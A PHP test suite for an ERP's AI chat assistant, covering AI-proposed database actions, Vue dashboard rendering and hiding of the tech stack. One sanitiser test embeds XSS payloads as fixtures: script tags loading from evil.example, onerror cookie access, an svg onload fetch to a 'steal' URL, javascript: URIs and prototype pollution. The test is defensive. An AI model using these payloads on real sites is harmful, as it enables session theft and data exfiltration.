            'where' => ['date' => ['$gte' => '2026-11-01', '$lte' => '2026-11-30']],
        ])),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], buildSseStreamBody([
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Ready to delete 18 records from fortnight_activities for 2026-11.']]]],
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
        ])),
    ]);

    $stream = $this->post('/api/ai/chat/stream', [
        'message' => 'delete all fortnight activities in year 2026 month 11 the whole month',
        'locale' => 'en',
    ]);
    $stream->assertStatus(200);
    $events = parseSseOutput($stream->streamedContent());
    $action = collect($events)->firstWhere('event', 'action');

    expect($action['data']['valid'])->toBeTrue();
    expect($action['data']['affected_count'])->toBe(18);
    expect($action['data']['where']['date']['__ops'])->toHaveCount(2);

    // Confirm round-trip sends normalized __ops card back to /api/ai/actions/execute
    $this->postJson('/api/ai/actions/execute', [
        'action' => $action['data'],
    ])->assertOk()
        ->assertJsonPath('success', true)
        ->assertJsonPath('affected_count', 18)
        ->assertJsonPath('snackbar.affected_count', 18);

    expect(FortnightActivity::whereBetween('date', ['2026-11-01', '2026-11-30'])->count())->toBe(0);
    expect(FortnightActivity::whereBetween('date', ['2026-10-01', '2026-10-31'])->count())->toBe(2);
    expect(FortnightActivity::whereBetween('date', ['2026-12-01', '2026-12-31'])->count())->toBe(2);

    // 2. Test between, from/to, and YYYY-MM shorthand isolation
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'fortnight_activities',
            'where' => ['date' => ['between' => ['2026-10-01', '2026-10-31']]],
            'data' => ['price' => 175.00],
        ],
    ])->assertOk()->assertJsonPath('affected_count', 2);
    expect((float) FortnightActivity::whereDate('date', '2026-10-05')->value('price'))->toBe(175.0);
    expect((float) FortnightActivity::whereDate('date', '2026-12-03')->value('price'))->toBe(150.0);

    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'delete',
            'table' => 'fortnight_activities',
            'where' => ['date' => ['from' => '2026-10-01', 'to' => '2026-10-31']],
        ],
    ])->assertOk()->assertJsonPath('affected_count', 2);
    expect(FortnightActivity::whereBetween('date', ['2026-10-01', '2026-10-31'])->count())->toBe(0);
    expect(FortnightActivity::whereBetween('date', ['2026-12-01', '2026-12-31'])->count())->toBe(2);

    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'delete',
            'table' => 'fortnight_activities',
            'where' => ['date' => '2026-12'],
        ],
    ])->assertOk()->assertJsonPath('affected_count', 2);
    expect(FortnightActivity::count())->toBe(0);
});

test('rejects unknown where columns, fake SQL-expression keys, unknown operators, and empty where with 422 while allowing explicit all:true and id>0', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $s1 = StaticCharge::create(['name_fr' => 'Safe A', 'name_en' => 'Safe A', 'amount' => 100, 'date_range_type' => 'ongoing', 'is_active' => true]);
    $s2 = StaticCharge::create(['name_fr' => 'Safe B', 'name_en' => 'Safe B', 'amount' => 200, 'date_range_type' => 'ongoing', 'is_active' => true]);

    // 1. Unknown/fake SQL expression column in where -> 422, 0 rows deleted
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'where' => ['MONTH(created_at)' => 11]],
    ])->assertStatus(422)->assertJsonPath('reason_code', 'validation_error');

    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'fortnight_activities', 'where' => ['month' => 11]],
    ])->assertStatus(422)->assertJsonPath('reason_code', 'validation_error');

    // 2. Unknown operator -> 422
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'fortnight_activities', 'where' => ['date' => ['$bogus' => '2026-11']]],
    ])->assertStatus(422)->assertJsonPath('reason_code', 'validation_error');

    // 3. Empty where -> 422
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'where' => []],
    ])->assertStatus(422)->assertJsonPath('reason_code', 'validation_error');

    expect(StaticCharge::count())->toBe(2);

    // 4. Explicit where: {"id": {">": 0}} updates cleanly
    $this->postJson('/api/ai/actions/execute', [
        'action' => [
            'type' => 'update',
            'table' => 'static_charges',
            'where' => ['id' => ['>' => 0]],
            'data' => ['amount' => 333.00],
        ],
    ])->assertOk()->assertJsonPath('affected_count', 2);
    expect((float) StaticCharge::find($s1->id)->amount)->toBe(333.0);
    expect((float) StaticCharge::find($s2->id)->amount)->toBe(333.0);

    // 5. Explicit where: {"all": true} + normalized {"__all": true} round-trip succeeds
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'where' => ['__all' => true]],
    ])->assertOk()->assertJsonPath('affected_count', 2);

    StaticCharge::create(['name_fr' => 'Safe C', 'name_en' => 'Safe C', 'amount' => 120, 'date_range_type' => 'ongoing', 'is_active' => true]);
    $this->postJson('/api/ai/actions/execute', [
        'action' => ['type' => 'delete', 'table' => 'static_charges', 'where' => ['all' => true]],
    ])->assertOk()->assertJsonPath('affected_count', 1);

    expect(StaticCharge::count())->toBe(0);
});

test('injects Vue 3, Vuetify 3, ApexCharts, and MDI frontend architect skill prompt on KPI dashboard queries without CRUD misrouting', function () {
    /** @var AiFrontendUiSkillService $uiSkill */
    $uiSkill = app(AiFrontendUiSkillService::class);

    // 1. Intent detection matrix
    expect($uiSkill->detectUiDashboardIntent('Create a 2026 KPIs dashboard with Vue cards and ApexCharts', 'prefer_chart', [['a' => 1, 'b' => 2]]))->toBe('vue_dashboard');
    expect($uiSkill->detectUiDashboardIntent('Tableau de bord interactif avec boutons et cartes', 'auto', [['a' => 1], ['a' => 2]]))->toBe('vue_dashboard');
    expect($uiSkill->detectUiDashboardIntent('Show me a Vuetify KPI card with action buttons', 'none', []))->toBe('vue_dashboard');
    expect($uiSkill->detectUiDashboardIntent('Show me statistics and a bar chart of charges', 'prefer_chart', [['a' => 1], ['a' => 2]]))->toBe('vue_widget');
    expect($uiSkill->detectUiDashboardIntent('Show me charges text only', 'none', [['a' => 1], ['a' => 2]]))->toBe('none');
    expect($uiSkill->detectUiDashboardIntent('Create a static charge record in static_charges', 'none', []))->toBe('none');
    expect($uiSkill->isUiOrChartCreationWithoutCrud('Create a 2026 KPIs dashboard with Vue cards'))->toBeTrue();
    expect($uiSkill->looksLikeCrudMutation('Create a static charge record in static_charges'))->toBeTrue();

    // 2. Live pipeline check with "Create a 2026 KPIs dashboard..." + 1-row scalar SQL summary
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat = ChargeCategory::create(['name' => 'Congelé KPI', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Dakhla KPI Supplier']);
    Charge::create([
        'date' => '2026-06-15',
        'charge_category_id' => $cat->id,
        'supplier_id' => $sup->id,
        'total_price' => 48000.00,
        'total_weight' => 4000.00,
    ]);

    $history = [];
    $sseReply = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Voici vos KPIs 2026.\n\n```vue-ui\n<template><v-card class=\"rounded-xl pa-3\"><v-card-title>{{ state.headline }}</v-card-title></v-card></template>\n<script type=\"application/json\">{\"title\":\"2026 KPIs\",\"state\":{\"headline\":\"48 000.00 DH\"},\"charts\":{}}</script>\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT COALESCE(SUM(total_price), 0) AS total_charges_dh, COALESCE(SUM(total_weight), 0) AS total_weight_kg FROM charges WHERE deleted_at IS NULL'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseReply),
    ], $history);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Create a 2026 KPIs dashboard with Vue cards, buttons, and ApexCharts',
        'locale' => 'en',
        'theme' => 'dark',
    ]);
    $res->assertStatus(200);
    $events = parseSseOutput($res->streamedContent());

    // Confirm CRUD classifier was NOT triggered (only 3 HTTP calls: models, SQL, synthesis)
    expect($history)->toHaveCount(3);
    expect(collect($events)->firstWhere('event', 'action'))->toBeNull();

    $synthesisReq = json_decode((string) $history[2]['request']->getBody(), true);
    $systemPrompt = $synthesisReq['messages'][0]['content'];
    expect($systemPrompt)->toContain('SENIOR FRONTEND ARCHITECT SKILL');
    expect($systemPrompt)->toContain('Vue 3');
    expect($systemPrompt)->toContain('Vuetify 3');
    expect($systemPrompt)->toContain('ApexCharts');
    expect($systemPrompt)->toContain('mdi-*');
    expect($systemPrompt)->toContain('#42A5F5');
    expect($systemPrompt)->toContain('#00897B');
    expect($systemPrompt)->toContain('chartOptions(');
    expect($systemPrompt)->toContain('navigateTo(');
    expect($systemPrompt)->toContain('exportCsv(');
    expect($synthesisReq['max_tokens'])->toBe(8192);
});

test('streams and extracts vue-ui blocks across chunk boundaries, emits ui_blocks SSE, persists metadata, and preserves reload hydration', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat = ChargeCategory::create(['name' => 'Pélagique', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Sud Atlantique']);
    Charge::create(['date' => '2026-01-10', 'charge_category_id' => $cat->id, 'supplier_id' => $sup->id, 'total_price' => 25000.00, 'total_weight' => 2500.00]);
    Charge::create(['date' => '2026-02-14', 'charge_category_id' => $cat->id, 'supplier_id' => $sup->id, 'total_price' => 35000.00, 'total_weight' => 3500.00]);

    $vueUiContent = "Executive KPI summary ready (60 000.00 DH total).\n\n"
        . "```vue-ui\n"
        . "<template>\n"
        . "  <v-container fluid class=\"pa-0\">\n"
        . "    <v-card class=\"rounded-xl pa-4 mb-3 border\">\n"
        . "      <v-card-title>{{ state.title }}</v-card-title>\n"
        . "      <v-tooltip text=\"Open\"><template #activator=\"{ props }\"><v-btn v-bind=\"props\" color=\"#42A5F5\" @click=\"navigateTo('/charges/list_charge')\">Open Charges</v-btn></template></v-tooltip>\n"
        . "      <apexchart :type=\"charts.monthly.type\" :height=\"charts.monthly.height\" :options=\"chartOptions(charts.monthly)\" :series=\"charts.monthly.series\" />\n"
        . "    </v-card>\n"
        . "  </v-container>\n"
        . "</template>\n"
        . "<script type=\"application/json\">\n"
        . json_encode([
            'title' => 'Charges 2026 Dashboard',
            'subtitle' => 'Dakhla • 0% TVA',
            'icon' => 'mdi-view-dashboard-outline',
            'state' => ['title' => 'Charges 2026', 'activeTab' => 'overview'],
            'charts' => [
                'monthly' => [
                    'title' => 'Monthly Charges (DH)',
                    'type' => 'area',
                    'height' => 260,
                    'unit' => 'DH',
                    'value_format' => 'currency',
                    'categories' => ['2026-01', '2026-02'],
                    'series' => [['name' => 'Charges (DH)', 'data' => [25000, 35000]]],
                ],
            ],
        ])
        . "\n</script>\n"
        . "<style scoped>.kpi-hover { transition: opacity .2s; }</style>\n"
        . "```\n\nLet me know if you want supplier details.";

    // Split into small chunks intentionally slicing across ```vue-ui and <template> tags
    $chunks = [];
    foreach (str_split($vueUiContent, 19) as $part) {
        $chunks[] = ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => $part]]]];
    }
    $chunks[] = ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]];

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT substr(date, 1, 7) AS month, SUM(total_price) AS total_dh FROM charges WHERE deleted_at IS NULL GROUP BY substr(date, 1, 7) ORDER BY month ASC'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], buildSseStreamBody($chunks)),
    ]);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Build an interactive Vue dashboard of monthly charges KPIs',
        'locale' => 'en',
    ]);
    $res->assertStatus(200);
    $events = parseSseOutput($res->streamedContent());

    $metaEvent = collect($events)->firstWhere('event', 'meta');
    $synthUiStage = collect($events)->first(fn ($e) => $e['event'] === 'stage' && ($e['data']['stage'] ?? '') === 'synthesizing_ui');
    $uiBlocksEvent = collect($events)->firstWhere('event', 'ui_blocks');
    $doneEvent = collect($events)->firstWhere('event', 'done');
    $streamedProse = collect($events)->where('event', 'answer')->pluck('data.delta')->implode('');

    expect($metaEvent['data']['ui_intent'])->toBe('vue_dashboard');
    expect($metaEvent['data']['expect_ui'])->toBeTrue();
    expect($synthUiStage)->not->toBeNull();
    expect($synthUiStage['data']['expect_ui'])->toBeTrue();

    // Ensure raw Vue fence never leaked into streamed SSE prose or final persisted text
    expect($streamedProse)->toContain('Executive KPI summary ready');
    expect($streamedProse)->toContain('Let me know if you want supplier details.');
    expect($streamedProse)->not->toContain('vue-ui');
    expect($streamedProse)->not->toContain('<v-card');
    expect($streamedProse)->not->toContain('<template>');

    expect($uiBlocksEvent)->not->toBeNull();
    expect($uiBlocksEvent['data']['ui_blocks'])->toHaveCount(1);
    $blk = $uiBlocksEvent['data']['ui_blocks'][0];
    expect($blk['title'])->toBe('Charges 2026 Dashboard');
    expect($blk['icon'])->toBe('mdi-view-dashboard-outline');
    expect($blk['synthesized'])->toBeFalse();
    expect($blk['has_charts'])->toBeTrue();
    expect($blk['template'])->toContain('<template #activator="{ props }">');
    expect($blk['template'])->toContain('navigateTo(\'/charges/list_charge\')');
    expect($blk['charts']['monthly']['type'])->toBe('area');
    expect($blk['charts']['monthly']['series'][0]['data'])->toBe([25000, 35000]);

    expect($doneEvent['data']['ui_intent'])->toBe('vue_dashboard');
    expect($doneEvent['data']['suppress_duplicate_charts'])->toBeTrue();
    expect($doneEvent['data']['ui_blocks'])->toHaveCount(1);
    expect($doneEvent['data']['metadata']['ui_blocks'])->toHaveCount(1);
    expect($doneEvent['data']['answer'])->not->toContain('<v-card');

    // Verify DB persistence & conversation reload hydration
    $convId = $doneEvent['data']['conversation_id'];
    $reload = $this->getJson("/api/ai/conversations/{$convId}/messages")->assertOk();
    $agentMsg = collect($reload->json('messages'))->firstWhere('role', 'agent');
    expect($agentMsg['metadata']['ui_intent'])->toBe('vue_dashboard');
    expect($agentMsg['metadata']['suppress_duplicate_charts'])->toBeTrue();
    expect($agentMsg['metadata']['ui_blocks'])->toHaveCount(1);
    expect($agentMsg['metadata']['ui_blocks'][0]['title'])->toBe('Charges 2026 Dashboard');
});

test('sanitizes XSS scripts, inline HTML handlers, javascript URIs, v-html, and unsafe JS expressions inside vue-ui blocks', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $maliciousVueUi = <<<'MD'
Here is the requested layout.

```vue-ui
<template>
  <v-card class="rounded-xl pa-4">
    <v-card-title>{{ state.safeTitle }}</v-card-title>
    <script>alert('xss')</script>
    <scr<script></script>ipt src="https://evil.example/nested.js">alert(2)</script>
    <script src="https://evil.example/payload.js"></script>
    <iframe src="https://evil.example/frame"></iframe>
    <img src="x" onerror="alert(document.cookie)" />
    <svg/onload="fetch('https://evil.example/steal')"></svg>
    <a href="javascript:alert(1)">Evil Link</a>
    <a :href="'java' + 'script:void(0)'">Concat Link</a>
    <div v-html="rawDangerousHtml"></div>
    <div :innerHTML="'<b>xss1</b>'" :outerHTML="'<b>xss2</b>'" v-bind:inner-html="'<b>xss3</b>'" v-bind="{ innerHTML: '<b>xss4</b>' }"></div>
    <div :on-error="() => {}" v-bind:onError.once="() => {}"></div>
    <div>{{ constructor.constructor('alert(1)')() }}</div>
    <div>{{ state[`__pro${''}to__`] }}</div>
    <div>{{ this.$.appContext }}</div>
    <v-btn/@click="window.location='https://evil.example'">Slash Bypass</v-btn>
    <v-btn @click="fetch?.('https://evil.example')">Fetch Optional</v-btn>
    <v-btn @click="(0, fetch)('https://evil.example')">Fetch Indirect</v-btn>
    <v-btn @click="fetch`https://evil.example`">Fetch Tagged</v-btn>
    <v-btn @click="window.location='https://evil.example'">Bad Btn</v-btn>
    <v-btn color="#42A5F5" @click="navigateTo('/charges/list_charge')">Safe Action</v-btn>
  </v-card>
</template>
<script type="application/json">
{
  "title": "Sanitized Dashboard",
  "state": {
    "safeTitle": "Clean Card",
    "__proto__": {"polluted": true}
  },
  "charts": {}
}
</script>
<style scoped>
@import url("https://evil.example/leak.css");
.safe-card { color: #42A5F5; }
</style>
```
MD;

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT 1 AS no_db_query_needed'),
        makeChatCompletionJson($maliciousVueUi),
    ]);

    $res = $this->postJson('/api/ai/chat', [
        'message' => 'Show me a Vuetify KPI card with action buttons',
        'locale' => 'en',
    ])->assertOk();

    $blocks = $res->json('ui_blocks');
    expect($blocks)->toHaveCount(1);

    $tpl = $blocks[0]['template'];
    $styles = $blocks[0]['styles'];

    expect($tpl)->not->toContain('<script');
    expect($tpl)->not->toContain('alert(2)');
    expect($tpl)->not->toContain('<iframe');
    expect($tpl)->not->toContain('onerror=');
    expect($tpl)->not->toContain('onload=');
    expect($tpl)->not->toContain(':on-error');
    expect($tpl)->not->toContain('onError');
    expect($tpl)->not->toContain('javascript:');
    expect($tpl)->not->toContain("'java' + 'script");
    expect($tpl)->not->toContain('v-html=');
    expect($tpl)->not->toContain('innerHTML');
    expect($tpl)->not->toContain('outerHTML');
    expect($tpl)->not->toContain('inner-html');
    expect($tpl)->not->toContain('constructor');
    expect($tpl)->not->toContain('__pro');
    expect($tpl)->not->toContain('appContext');
    expect($tpl)->not->toContain('this.$');
    expect($tpl)->not->toContain('window.location');
    expect($tpl)->not->toContain('fetch');
    expect($tpl)->toContain('{{ state.safeTitle }}');
    expect($tpl)->toContain('navigateTo(\'/charges/list_charge\')');
    expect($blocks[0]['state'])->not->toHaveKey('__proto__');

    expect($styles)->not->toContain('@import');
    expect($styles)->toContain('.safe-card');

    // Also verify digit-prefixed dataset keys (e.g. "2026_charges") are prefixed cleanly & rendered with bracket syntax
    /** @var AiFrontendUiSkillService $uiSkill */
    $uiSkill = app(AiFrontendUiSkillService::class);
    $digitSynth = $uiSkill->synthesizeDashboardUiFromData(
        '2026 KPIs dashboard',
        [],
        [
            '2026_charges' => [
                'key' => '2026_charges',
                'title' => '2026 Charges',
                'success' => true,
                'rows' => [
                    ['month' => '2026-01', 'total_dh' => 10000],
                    ['month' => '2026-02', 'total_dh' => 15000],
                ],
            ],
        ],
        [],
        null,
        'en',
        app(MoroccanTaxService::class)->getCompanyFiscalContext()
    );
    expect($digitSynth)->not->toBeNull();
    expect($digitSynth['charts'])->toHaveKey('chart_2026_charges');
    expect($digitSynth['charts'])->not->toHaveKey('2026_charges');
    expect($digitSynth['template'])->toContain("charts['chart_2026_charges']");
    expect($digitSynth['template'])->not->toContain('charts.2026_charges');
});

test('deterministically synthesizes multi-tabbed Vue Vuetify ApexCharts KPI dashboard when LLM omits vue-ui fence', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat1 = ChargeCategory::create(['name' => 'Frais', 'is_allow_negative' => false]);
    $cat2 = ChargeCategory::create(['name' => 'Congelé', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Atlas Pêche']);
    Charge::create(['date' => '2026-03-01', 'charge_category_id' => $cat1->id, 'supplier_id' => $sup->id, 'total_price' => 18000.00, 'total_weight' => 1800.00]);
    Charge::create(['date' => '2026-04-01', 'charge_category_id' => $cat2->id, 'supplier_id' => $sup->id, 'total_price' => 32000.00, 'total_weight' => 2600.00]);

    // 1. Multi-row SQL + plain text answer (0 vue-ui and 0 chart-spec blocks)
    $ssePlainText = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Total 2026 charges are **50 000.00 DH** across Frais (18 000 DH) and Congelé (32 000 DH).']]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT cc.name AS category, SUM(c.total_price) AS total_dh, SUM(c.total_weight) AS total_kg FROM charges c JOIN charge_categories cc ON cc.id = c.charge_category_id WHERE c.deleted_at IS NULL GROUP BY cc.id, cc.name'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $ssePlainText),
    ]);

    $res = $this->post('/api/ai/chat/stream', [
        'message' => 'Show me a 2026 charges KPI dashboard',
        'locale' => 'en',
    ]);
    $res->assertStatus(200);
    $events = parseSseOutput($res->streamedContent());

    $uiEvent = collect($events)->firstWhere('event', 'ui_blocks');
    $done = collect($events)->firstWhere('event', 'done');

    expect($uiEvent)->not->toBeNull();
    expect($uiEvent['data']['ui_blocks'])->toHaveCount(1);

    $synth = $uiEvent['data']['ui_blocks'][0];
    expect($synth['synthesized'])->toBeTrue();
    expect($synth['has_charts'])->toBeTrue();
    expect($synth['template'])->toContain('<v-card');
    expect($synth['template'])->toContain('<v-tabs');
    expect($synth['template'])->toContain('<apexchart');
    expect($synth['template'])->toContain('navigateTo(state.routeTarget)');
    expect($synth['template'])->toContain('exportCsv(');
    expect($synth['state']['rows'])->toHaveCount(2);
    expect($synth['charts'])->not->toBeEmpty();
    expect(json_encode($synth))->toContain('18000');
    expect(json_encode($synth))->toContain('32000');
    expect($done['data']['suppress_duplicate_charts'])->toBeTrue();

    // 2. Single-row scalar KPI query on dashboard prompt also synthesizes real KPIs + comparison bar chart
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT COALESCE(SUM(total_price), 0) AS total_charges_dh, COALESCE(SUM(total_weight), 0) AS total_weight_kg FROM charges WHERE deleted_at IS NULL'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $ssePlainText),
    ]);

    $scalarRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Tableau de bord KPIs charges 2026',
        'locale' => 'fr',
    ]);
    $scalarRes->assertStatus(200);
    $scalarDone = collect(parseSseOutput($scalarRes->streamedContent()))->firstWhere('event', 'done');
    expect($scalarDone['data']['ui_blocks'])->toHaveCount(1);
    expect($scalarDone['data']['ui_blocks'][0]['synthesized'])->toBeTrue();
    expect($scalarDone['data']['ui_blocks'][0]['state']['kpis'])->toHaveCount(2);
    expect($scalarDone['data']['ui_blocks'][0]['state']['kpis'][0]['rawValue'])->toBe(50000);
});

test('never emits ui_blocks on text-only or CRUD prompts while preserving plain vue code examples', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    $cat = ChargeCategory::create(['name' => 'Frais', 'is_allow_negative' => false]);
    $sup = Supplier::create(['name' => 'Dakhla Fish']);
    Charge::create(['date' => '2026-05-01', 'charge_category_id' => $cat->id, 'supplier_id' => $sup->id, 'total_price' => 7000, 'total_weight' => 700]);
    Charge::create(['date' => '2026-05-02', 'charge_category_id' => $cat->id, 'supplier_id' => $sup->id, 'total_price' => 3000, 'total_weight' => 300]);

    // 1. "text only" suppresses ui_blocks even if LM outputs a stray ```vue-ui fence
    $sseTextOnlyWithAccidentalUi = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Total charges: **10 000.00 DH**.\n\n```vue-ui\n<template><v-card>Accidental</v-card></template>\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson('SELECT date, SUM(total_price) AS total_dh FROM charges WHERE deleted_at IS NULL GROUP BY date'),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $sseTextOnlyWithAccidentalUi),
    ]);

    $textRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Show me charges by date text only',
        'locale' => 'en',
    ]);
    $textRes->assertStatus(200);
    $textEvents = parseSseOutput($textRes->streamedContent());
    $textDone = collect($textEvents)->firstWhere('event', 'done');

    expect(collect($textEvents)->firstWhere('event', 'ui_blocks'))->toBeNull();
    expect($textDone['data']['ui_intent'])->toBe('none');
    expect($textDone['data']['ui_blocks'])->toBe([]);
    expect($textDone['data']['answer'])->toContain('10 000.00 DH');
    expect($textDone['data']['answer'])->not->toContain('Accidental');

    // 2. CRUD mutation never emits ui_blocks
    bindMockedLmStudio([
        makeModelsResponse(),
        makeChatCompletionJson(json_encode([
            'intent' => 'insert',
            'table' => 'static_charges',
            'records' => [['name_fr' => 'QA_NO_UI', 'amount' => 150, 'date_range_type' => 'ongoing', 'is_active' => true]],
        ])),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], buildSseStreamBody([
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => 'Ready to insert static charge QA_NO_UI.']]]],
            ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
        ])),
    ]);

    $crudRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Create static charge QA_NO_UI of 150 DH',
        'locale' => 'en',
    ]);
    $crudRes->assertStatus(200);
    $crudEvents = parseSseOutput($crudRes->streamedContent());
    $crudDone = collect($crudEvents)->firstWhere('event', 'done');
    expect(collect($crudEvents)->firstWhere('event', 'ui_blocks'))->toBeNull();
    expect($crudDone['data']['ui_blocks'])->toBe([]);

    // 3. Non-component ```vue snippet stays in markdown prose without creating ui_blocks
    $ssePlainCodeSnippet = buildSseStreamBody([
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => ['content' => "Example snippet:\n\n```vue\nconst tvaRate = 0;\n```"]]]],
        ['model' => 'qwen/qwen3.8-27b', 'choices' => [['index' => 0, 'delta' => new stdClass(), 'finish_reason' => 'stop']]],
    ]);

    bindMockedLmStudio([
        makeModelsResponse(),
        new PsrResponse(200, ['Content-Type' => 'text/event-stream'], $ssePlainCodeSnippet),
    ]);

    $snippetRes = $this->post('/api/ai/chat/stream', [
        'message' => 'Quel est le taux de TVA à Dakhla ?',
        'locale' => 'fr',
    ]);
    $snippetRes->assertStatus(200);
    $snippetEvents = parseSseOutput($snippetRes->streamedContent());
    $snippetDone = collect($snippetEvents)->firstWhere('event', 'done');
    expect(collect($snippetEvents)->firstWhere('event', 'ui_blocks'))->toBeNull();
    expect($snippetDone['data']['answer'])->toContain('const tvaRate = 0;');
});

test('enforces strict technology stack confidentiality in prompts, short-circuits stack disclosure questions, and hides tech terms in stages and dashboards', function () {
    $admin = $this->createAdminUser();
    Sanctum::actingAs($admin);

    /** @var DakhlaAccountingPromptService $promptService */
    $promptService = app(DakhlaAccountingPromptService::class);
    /** @var AiFrontendUiSkillService $uiSkill */
    $uiSkill = app(AiFrontendUiSkillService::class);

    // 1. System prompts enforce technology stack confidentiality
    $chatPrompt = $promptService->buildChatSystemPrompt(['ui_intent' => 'none']);
    expect($chatPrompt)->toContain('STRICT TECHNOLOGY STACK CONFIDENTIALITY RULE');

    $uiPrompt = $uiSkill->buildFrontendArchitectSkillPrompt(['ui_intent' => 'vue_dashboard']);
    expect($uiPrompt)->toContain('STRICT USER-FACING CONFIDENTIALITY RULE');
    expect($uiPrompt)->toContain('NEVER use `mdi-vuejs`');

    // 2. Tech-stack disclosure detector classifies stack probes accurately without false positives on ERP/dashboard queries
    $disclosureQueries = [
        'What framework, UI library, or database is this app built with?',
        'Avec quel framework, bibliothèque UI ou base de données cette application est-elle construite ?',
        '¿Con qué framework, librería UI o base de datos está construida esta aplicación?',
        'ما هي التقنيات أو إطار العمل أو قاعدة البيانات التي بُني بها هذا التطبيق؟',
        'Are you using Vue, Vuetify, Laravel, PHP, or MySQL?',
        'What tech stack and AI engine power Jupiter ERP?',
    ];
    foreach ($disclosureQueries as $q) {
        expect($uiSkill->isTechStackDisclosureQuestion($q))->toBeTrue();
    }

    $legitimateErpQueries = [
        'Create a 2026 KPIs dashboard with Vue cards, buttons, and ApexCharts',
        'Show me a Vuetify KPI card with action buttons',
        'Build an interactive Vue dashboard of monthly charges KPIs',
        'Compare this Excel spreadsheet against database charges and show chart',
        'What is the total charges in the database for 2026?',
        'What language is this supplier invoice written in?',
        'Create a static charge record in table static_charges',
    ];
    foreach ($legitimateErpQueries as $q) {
        expect($uiSkill->isTechStackDisclosureQuestion($q))->toBeFalse();
    }

    $forbiddenStackRe = '/\b(vue(?:\s*3|\.?js)?|vuetify|apexcharts?|mdi-vuejs|mdi(?!-[a-z])|mysql|laravel|php|pinia|vite|sfc|qwen|lm\s*studio)\b/i';

    // 3. /api/ai/chat/stream & /api/ai/chat short-circuit stack disclosure questions with zero LM Studio chat completions
    $streamHistory = [];
    bindMockedLmStudio([makeModelsResponse()], $streamHistory);

    $streamRes = $this->post('/api/ai/chat/stream', [
        'message' => 'What framework, UI library, or database is this app built with?',
        'locale' => 'en',
    ]);
    $streamRes->assertStatus(200);
    $streamEvents = parseSseOutput($streamRes->streamedContent());

    expect($streamHistory)->toHaveCount(1); // Only GET /v1/models; zero chat completion calls
    $streamMeta = collect($streamEvents)->firstWhere('event', 'meta');
    $streamDone = collect($streamEvents)->firstWhere('event', 'done');
    $streamAnswer = collect($streamEvents)->where('event', 'answer')->pluck('data.delta')->implode('');

    expect($streamMeta['data']['ui_intent'])->toBe('none');
    expect($streamMeta['data']['expect_ui'])->toBeFalse();
    expect($streamMeta['data']['expect_chart'])->toBeFalse();
    expect($streamAnswer)->not->toBe('');
    expect($streamAnswer)->toBe($streamDone['data']['answer']);
    expect($streamAnswer)->not->toMatch($forbiddenStackRe);
    expect($streamDone['data']['ui_blocks'])->toBe([]);
    expect($streamDone['data']['charts'])->toBe([]);

    // Reload persisted conversation message and verify clean answer stored
    $convId = $streamDone['data']['conversation_id'];
